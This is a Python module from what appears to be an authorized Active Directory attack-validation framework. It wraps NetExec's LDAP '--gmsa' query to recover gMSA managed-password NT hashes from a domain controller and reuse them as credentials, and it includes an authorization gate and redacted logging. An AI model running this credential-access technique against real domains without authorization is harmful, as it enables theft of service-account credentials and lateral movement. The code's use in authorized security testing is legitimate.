"""Read an authorized gMSA's managed-password NT hash through NetExec LDAP.

The result is a runtime credential for the named machine account. The public
receipt contains only account names and counts, never the returned hash.
"""
from __future__ import annotations

import re

from .. import proof, states
from ..recommend import ParamSpec, ParamValue, values
from .base import ExecutorContext, SecretReveal, StepRecord, ValidationExecutor, redact_argv


_ACCOUNT = re.compile(
    r"(?im)^.*?\bAccount:\s+(?P<name>[\w.-]+\$)\s+NTLM:\s+"
    r"(?P<value>[0-9a-f]{32}|<no read permissions>)"
)


def parse_gmsa(output: str) -> dict[str, str | None]:
    """Return observed gMSAs, with None where LDAP withheld the password."""
    result = {}
    for match in _ACCOUNT.finditer(output or ""):
        value = match["value"]
        result[match["name"]] = (value.lower() if re.fullmatch(r"[0-9a-f]{32}", value, re.I)
                                  else None)
    return result


def _short_principal(principal: str) -> str:
    return (principal or "").rsplit("\\", 1)[-1].split("@", 1)[0]


def _auth_argv(ctx: ExecutorContext) -> list[str] | None:
    cfg = ctx.config
    caps = ctx.input_caps or {}
    principal = _short_principal(caps.get("principal") or cfg.username or "")
    if not principal:
        return None
    argv = ["-d", cfg.domain, "-u", principal]
    if caps.get("nt_hash"):
        return argv + ["-H", caps["nt_hash"]]
    if caps.get("password"):
        return argv + ["-p", caps["password"]]
    if caps.get("aes_key"):
        return argv + ["--aesKey", caps["aes_key"], "-k"]
    if caps.get("ccache"):
        return argv + ["--use-kcache"]
    if cfg.nt_hash:
        return argv + ["-H", cfg.nt_hash]
    if cfg.password is not None:
        return argv + ["-p", cfg.password]
    if cfg.aes_key:
        return argv + ["--aesKey", cfg.aes_key, "-k"]
    return None


class GMSAReadExecutor(ValidationExecutor):
    recovers_credentials = True
    technique = "GMSA-READ"
    technique_class = "credential_access"
    terminal_kind = "secret_recovered"
    mutating = False
    verified_recipe = True  # an authorized lab DC: <machine-account>$ read <managed-account>$, then LDAP auth succeeded
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_LOOTED_CREDS})
    recipe_ref = ("nxc ldap <dc> <authorized identity> --gmsa; parse a 32-hex NTLM "
                  "hash for the selected gMSA; no directory mutation")

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        return [
            ParamSpec(name="dc_host", kind="target_host",
                      description="Domain controller queried for gMSA managed passwords.",
                      recommended=ctx.config.dc_ip,
                      rationale="Use the configured domain controller."),
            ParamSpec(name="gmsa_account", kind="free", required=False,
                      description="Optional gMSA account to recover; blank selects all readable accounts.",
                      recommended=(finding.entity or {}).get("gmsa_account") or "",
                      rationale="Restrict to the selected gMSA when known."),
        ]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict:
        v = values(params)
        target = dict(ctx.config.resolve_target_identity(v["dc_host"]))
        selected = (v["gmsa_account"] or "").strip()
        if not selected:
            observed = ((getattr(ctx, "_last_artifact", None) or {})
                        .get("terminal_fact") or {}).get("accounts") or []
            selected = observed[0] if len(observed) == 1 else ""
        if selected:
            target["principal"] = selected if selected.endswith("$") else selected + "$"
        return target

    def steps_preview(self, ctx, finding, params) -> list[str]:
        return ["nxc ldap <dc_host> <auth> --gmsa (read-only managed-password query)"]

    def read_argv(self, ctx, dc_host: str) -> list[str] | None:
        auth = _auth_argv(ctx)
        return ["nxc", "ldap", dc_host, *auth, "--gmsa"] if auth else None

    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        v = values(params)
        dc_host, selected = v["dc_host"], (v["gmsa_account"] or "").strip()
        gate = {"classifier": "not_required", "op": None}
        artifact = {
            "steps": [], "gate": gate,
            "mutation": {"applied": False,
                         "rollback": {"performed": False, "method": None, "verified": True}},
            "terminal_fact": None, "complete": False, "errors": [], "_reveal": [],
        }
        verdict = ctx.authorizer.authorize("gmsa_read", {"dc_host": dc_host,
                                                        "account": selected or "*"})
        if verdict == "denied":
            gate.update(classifier="denied", op="gmsa_read")
            artifact["errors"].append("gate_denied:gmsa_read")
            return artifact
        if verdict == "approved":
            gate.update(classifier="approved", op="gmsa_read")
        argv = self.read_argv(ctx, dc_host)
        if argv is None:
            artifact["errors"].append("missing_auth")
            return artifact
        res = ctx.runner.run(argv, env=dict(ctx.env) if ctx.env else None,
                             timeout=ctx.config.tool_timeout_s)
        records = parse_gmsa((res.stdout or "") + "\n" + (res.stderr or ""))
        if selected:
            records = {name: value for name, value in records.items()
                       if name.rstrip("$").casefold() == selected.rstrip("$").casefold()}
        clean_run = res.returncode == 0 and not res.error and not res.timed_out
        recovered = {name: value for name, value in records.items() if value} if clean_run else {}
        artifact["_reveal"] = [SecretReveal(self.technique, "nt_hash",
                                            f"{name}@{ctx.config.domain}", value)
                               for name, value in sorted(recovered.items())]
        ok = bool(recovered)
        artifact["steps"].append(StepRecord(
            name="gmsa_password_read", ok=ok, argv_display=redact_argv(argv),
            returncode=res.returncode,
            note=(f"{len(recovered)} account hash(es) recovered" if ok
                  else "no readable gMSA hash confirmed")).as_step())
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind, ok=ok,
            predicate=f"read a managed-password NT hash from {dc_host}",
            proof_token=proof.proof_token(self.technique, ctx.config.domain, dc_host,
                                          *sorted(recovered)),
            extra={"account_count": len(recovered), "accounts": sorted(recovered)},
        )
        artifact["complete"] = ok
        if not ok:
            artifact["errors"].append("gmsa_hash_not_recovered")
        return artifact

    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))
